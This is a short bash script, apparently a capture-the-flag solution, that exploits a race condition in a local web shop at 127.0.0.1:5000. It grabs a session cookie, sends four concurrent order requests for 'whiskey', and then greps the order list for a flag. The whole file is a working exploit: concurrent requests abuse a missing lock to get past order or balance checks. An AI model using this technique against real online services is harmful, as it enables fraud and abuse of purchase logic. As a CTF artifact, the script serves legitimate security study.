#!/bin/bash
# Race condition
host="http://127.0.0.1:5000"
cookie=$(curl -I $host | grep -i Set-Cookie | sed 's/^Set-Cookie: //;s/;.*//')
echo $cookie
curl $host/order -H "Content-Type: application/json" --cookie "$cookie" -d '{"item":"whiskey","quantity":"1"}' &
curl $host/order -H "Content-Type: application/json" --cookie "$cookie" -d '{"item":"whiskey","quantity":"1"}' &
curl $host/order -H "Content-Type: application/json" --cookie "$cookie" -d '{"item":"whiskey","quantity":"1"}' &
curl $host/order -H "Content-Type: application/json" --cookie "$cookie" -d '{"item":"whiskey","quantity":"1"}' &
wait
curl $host/order-list --cookie "$cookie" | grep "Flag"